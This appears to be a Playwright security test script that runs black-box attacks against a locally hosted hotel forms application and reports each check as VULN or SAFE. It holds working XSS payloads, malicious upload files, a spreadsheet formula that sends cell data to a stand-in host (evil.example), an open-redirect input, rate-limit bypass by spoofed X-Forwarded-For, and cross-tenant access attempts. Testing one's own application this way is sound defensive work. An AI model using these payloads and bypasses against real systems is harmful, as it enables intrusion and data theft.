// Black-box attack tests against the running app. "VULN" = attack worked; "SAFE" = blocked.
const { chromium } = require('playwright');
const fs = require('fs');
const XLSX = require('/home/user/velkomo-signa/node_modules/xlsx');
const pg = require('/home/user/velkomo-signa/node_modules/postgres'); const sql = (pg.default || pg)('postgres://postgres:postgres@localhost:5432/signa');
const B = 'http://localhost:3000';
const out = []; const rep = (vuln, m) => { out.push([vuln, m]); console.log((vuln ? 'VULN ' : 'SAFE ') + m); };
const H1 = sql`(select id from properties where property_code = 'HTL01')`, H2 = sql`(select id from properties where property_code = 'HTL02')`;
async function login(ctx, code, user, pw = 'Welcome123', extraHeaders) {
  const p = ctx.pages()[0] || await ctx.newPage(); await ctx.clearCookies();
  if (extraHeaders) await p.setExtraHTTPHeaders(extraHeaders);
  await p.goto(B + '/login'); if (await p.locator('#change-property').count()) await p.click('#change-property');
  await p.fill('#property', code); await p.fill('#username', user); await p.fill('#password', pw); await p.click('button[type=submit]');
  await p.waitForURL((u) => !u.pathname.startsWith('/login'), { timeout: 4000 }).catch(() => {}); await p.waitForLoadState('networkidle');
  if (p.url().includes('/privacy/accept')) { await p.click('button:has-text("I agree")'); await p.waitForURL((u) => !u.pathname.startsWith('/privacy')); }
  return p;
}
(async () => {
  await sql`delete from rate_limits`; await sql`update users set failed_logins = 0, locked_until = null`;
  const b = await chromium.launch(); const dialogs = [];
  const mk = async () => { const c = await b.newContext(); const p = await c.newPage(); p.on('dialog', (d) => { dialogs.push(d.message()); d.dismiss(); }); return c; };

  // 1. headers
  const r0 = await fetch(B + '/login'); const h = Object.fromEntries(r0.headers);
  rep(!h['content-security-policy'], 'Content-Security-Policy header ' + (h['content-security-policy'] ? 'present' : 'missing'));
  rep(!h['strict-transport-security'], 'HSTS header ' + (h['strict-transport-security'] ? 'present' : 'missing'));
  rep(!!h['x-powered-by'], 'X-Powered-By ' + (h['x-powered-by'] ? 'reveals framework' : 'hidden'));

  // 2. open redirect after login
  const c1 = await mk(); const p1 = c1.pages()[0];
  await p1.goto(B + '/login?next=' + encodeURIComponent('/\\evil.example/steal'));
  await p1.fill('#property', 'HTL01'); await p1.fill('#username', 'john'); await p1.fill('#password', 'Welcome123'); await p1.click('button[type=submit]');
  await p1.waitForTimeout(2500); rep(!p1.url().startsWith(B), 'open redirect via next=/\\evil → ' + p1.url());

  // 3. account enumeration via forgot password
  const c2 = await mk(); const p2 = c2.pages()[0];
  const forgot = async (u) => { await p2.goto(B + '/forgot-password'); await p2.fill('input[name=property]', 'HTL01'); await p2.fill('input[name=username]', u); await p2.click('button[type=submit]'); await p2.waitForTimeout(1200); return (await p2.locator('main').innerText()).slice(0, 300); };
  const [nm] = await sql`select username from users where property_id = ${H1} and email is null and active limit 1`;
  const a = nm ? await forgot(nm.username) : '', z = await forgot('no-such-user-xyz');
  rep(nm && a !== z, `forgot-password answers differ for a real account (${nm && nm.username}) vs a made-up one (account enumeration)`);

  // 4. rate limit bypass with spoofed X-Forwarded-For
  await sql`delete from rate_limits`; let blocked = 0;
  for (let i = 0; i < 35; i++) {
    const c = await b.newContext({ extraHTTPHeaders: { 'x-forwarded-for': `10.9.${i}.1, 203.0.113.9` } }); const p = await c.newPage();
    await p.goto(B + '/login'); await p.fill('#property', 'HTL01'); await p.fill('#username', 'nobody' + i); await p.fill('#password', 'x'); await p.click('button[type=submit]'); await p.waitForTimeout(250);
    if ((await p.locator('body').innerText()).includes('Too many attempts')) blocked++; await c.close();
  }
  rep(blocked === 0, `35 sign-in attempts rotating a fake X-Forwarded-For (proxy appends the real IP): ${blocked} blocked by the IP rate limit`);
  await sql`delete from rate_limits`;

  // 5. account lockout still protects a single account
  const c3 = await mk(); for (let i = 0; i < 5; i++) await login(c3, 'HTL01', 'ravi', 'wrong' + i);
  const p3 = await login(c3, 'HTL01', 'ravi'); rep(!p3.url().includes('/login'), 'correct password accepted right after 5 wrong ones (no lockout)');
  await sql`update users set failed_logins = 0, locked_until = null`; await sql`delete from rate_limits`;

  // 6. stored XSS in answers + form title
  const [form] = await sql`select id, short_code from forms where property_id = ${H1} and title = 'Leave Request'`;
  const xss = `<img src=x onerror="alert('xss-answer')"><script>alert('xss-script')</script>`;
  const jp = await login(await mk(), 'HTL01', 'john'); await jp.goto(B + '/f/' + form.short_code);
  await jp.selectOption('select', { index: 1 }); await jp.locator('input[type=date]').nth(0).fill('2027-02-01'); await jp.locator('input[type=date]').nth(1).fill('2027-02-02'); await jp.fill('input[type=number]', '1');
  await jp.locator('textarea').first().fill(xss);
  await jp.locator('input[type=text]').first().fill('=HYPERLINK("http://evil.example/?"&A1,"click")').catch(() => {});
  const cv = jp.locator('canvas'); await cv.scrollIntoViewIfNeeded(); const bx = await cv.boundingBox(); await jp.mouse.move(bx.x + 20, bx.y + 40); await jp.mouse.down(); await jp.mouse.move(bx.x + 120, bx.y + 50, { steps: 5 }); await jp.mouse.up();
  await jp.click('button:has-text("Submit")'); await jp.waitForSelector('text=reference number', { timeout: 10000 });
  const ref = (await jp.locator('.font-mono').first().innerText()).trim(); const [sub] = await sql`select id, verify_code from submissions where ref_no = ${ref} and property_id = ${H1}`;
  const ap = await login(await mk(), 'HTL01', 'admin');
  for (const path of [`/submissions/${sub.id}`, `/print/${sub.id}`, '/approvals', '/submissions', '/']) { await ap.goto(B + path); await ap.waitForTimeout(600); }
  rep(dialogs.length > 0, `stored XSS in answers shown to admin (pages, print, lists): ${dialogs.length} script(s) ran`);

  // 7. Excel / CSV formula injection
  const xl = await ap.request.get(B + `/api/export/${form.id}?format=csv`); const csv = await xl.text();
  rep(/(^|,)"?=HYPERLINK/m.test(csv), 'CSV export keeps a formula answer as a live formula (=HYPERLINK…)');

  // 8. cross-tenant: HTL02 admin reads HTL01 request, file, export, PDF
  const bp = await login(await mk(), 'HTL02', 'admin');
  const t1 = await bp.request.get(B + `/submissions/${sub.id}`); const t1t = await t1.text();
  rep(t1t.includes(ref) && !/not found/i.test(t1t), 'other organisation\'s admin opens the request page');
  const t2 = await bp.request.get(B + `/api/export/${form.id}`); rep(t2.ok(), `other organisation's admin exports the form (${t2.status()})`);
  const t3 = await bp.request.get(B + `/api/pdf?ids=${sub.id}`); rep(t3.ok() && (t3.headers()['content-type'] || '').includes('pdf'), `other organisation's admin downloads the PDF (${t3.status()})`);
  const [fileRow] = await sql`select id from files where property_id = ${H1} and not is_public and attached_at is not null limit 1`;
  if (fileRow) { const t4 = await bp.request.get(B + `/api/files/${fileRow.id}`); rep(t4.ok(), `other organisation's admin downloads an attachment (${t4.status()})`); }
  const t5 = await bp.request.get(B + `/api/files/zip?submission=${sub.id}`); rep(t5.ok(), `other organisation's admin downloads the ZIP (${t5.status()})`);

  // 9. unauthenticated endpoints
  const anon = await mk(); const an = anon.pages()[0];
  for (const u of ['/api/my-data', `/api/export/${form.id}`, `/api/pdf?ids=${sub.id}`, '/platform', '/platform/billing-export', '/api/cron/reminders']) {
    const r = await an.request.get(B + u, { maxRedirects: 0 }); rep(r.status() === 200, `anonymous GET ${u} → ${r.status()}`);
  }
  const vr = await an.request.get(B + '/v/' + sub.verify_code); const vt = await vr.text(); rep(vt.includes('evil') || vt.includes('onerror'), 'verify page leaks answers');

  // 10. hotel admin → platform, platform session → hotel
  await ap.goto(B + '/platform'); rep(ap.url().endsWith('/platform'), 'hotel admin opens the Platform');
  const pl = await login(await mk(), 'PLATFORM', 'superadmin', 'superadmin1'); await pl.goto(B + '/users'); rep(!pl.url().includes('/login') && pl.url().endsWith('/users'), 'Platform session opens a hotel page');

  // 11. logout really ends the session
  const cj = jp.context(); const cookies = await cj.cookies(); await jp.goto(B + '/settings'); await jp.locator('button:has-text("Sign out")').first().click(); await jp.waitForURL(/login/);
  const replay = await b.newContext(); await replay.addCookies(cookies); const rp = await replay.newPage(); await rp.goto(B + '/requests'); rep(!rp.url().includes('/login'), 'old session cookie still works after sign-out');

  // 12. upload tricks
  const up = await login(await mk(), 'HTL01', 'john');
  const tryUp = async (name, type, body) => { const r = await up.request.post(B + '/api/upload', { multipart: { code: form.short_code, file: { name, mimeType: type, buffer: Buffer.from(body) } } }); return r.status(); };
  rep((await tryUp('evil.html', 'text/html', '<script>alert(1)</script>')) === 200, 'HTML file upload accepted');
  rep((await tryUp('evil.pdf', 'application/pdf', '<html><script>alert(1)</script></html>')) === 200, 'HTML disguised as PDF accepted');
  rep((await tryUp('logo.svg', 'image/svg+xml', '<svg onload="alert(1)"/>')) === 200, 'SVG upload accepted');


  // 13. cross-organisation access grant (database refuses a link to another organisation's form)
  const [f2] = await sql`select id from forms where property_id = ${H2} limit 1`; const [u1] = await sql`select id from users where property_id = ${H1} and username = 'john'`;
  let refused = false; try { await sql`insert into form_access (property_id, form_id, user_id, access) values (${H1.text ? null : (await sql`select id from properties where property_code='HTL01'`)[0].id}, ${f2.id}, ${u1.id}, 'review')`; } catch (e) { refused = /TENANT_MISMATCH/.test(e.message); }
  rep(!refused, 'grant access to another organisation\'s form');

  // 14. file id typed into your own answer + your status link
  const [pub] = await sql`select short_code, schema from forms where property_id = ${H1} and visibility = 'public' and status = 'published' limit 1`;
  const [victim] = await sql`select id from files where property_id = ${H1} and not is_public and attached_at is not null limit 1`;
  if (pub && victim) {
    const ac = await mk(); const fp = ac.pages()[0]; await fp.goto(B + '/f/' + pub.short_code);
    for (const el of await fp.locator('form input[type=text], form input:not([type]), form textarea').all()) await el.fill('see ' + victim.id).catch(() => {});
    for (const el of await fp.locator('form input[type=email]').all()) await el.fill('x@example.org');
    await fp.click('button:has-text("Submit")'); await fp.waitForSelector('text=reference number', { timeout: 10000 });
    const href = await fp.locator('a:has-text("Track status")').getAttribute('href'); const tok = href.split('/s/')[1];
    const r = await fp.request.get(B + `/api/files/${victim.id}?s=${tok}`); rep(r.ok(), `read someone else's attachment by typing its id into an answer (${r.status()})`);
  }

  // 15. e-mail approval link after the approver is deactivated
  const [tokRow] = await sql`select a.id as approval, a.approver_user_id as uid from approvals a join submissions s on s.id = a.submission_id where s.ref_no = ${ref} and s.property_id = ${H1} and a.decision = 'pending' limit 1`;
  if (tokRow) {
    const [mail] = await sql`select html from email_log where html like ${'%' + ref + '%'} and html like '%/a/%' order by created_at desc limit 1`;
    const link = mail && (mail.html.match(/\/a\/[A-Za-z0-9_-]+/) || [])[0];
    if (link) {
      const [ap2] = await sql`select a.approver_user_id from action_tokens t join approvals a on a.id = t.approval_id where t.token_hash = encode(sha256(${link.slice(3)}::bytea), 'hex')`.catch(() => [null]);
      const uid = ap2 ? ap2.approver_user_id : tokRow.uid;
      await sql`update users set active = false where id = ${uid}`;
      const lp = (await mk()).pages()[0]; await lp.goto(B + link); const body = await lp.locator('body').innerText();
      rep(body.includes('evil') || /Your decision/.test(body), 'deactivated approver\'s e-mail link still shows the request / decision form');
      await sql`update users set active = true where id = ${uid}`;
    }
  }
  console.log('\nfound', out.filter((x) => x[0]).length, 'issues of', out.length, 'checks'); console.log('dialogs:', dialogs);
  await b.close(); await sql.end();
})().catch((e) => { console.error('STOPPED', e.message); process.exit(1); });
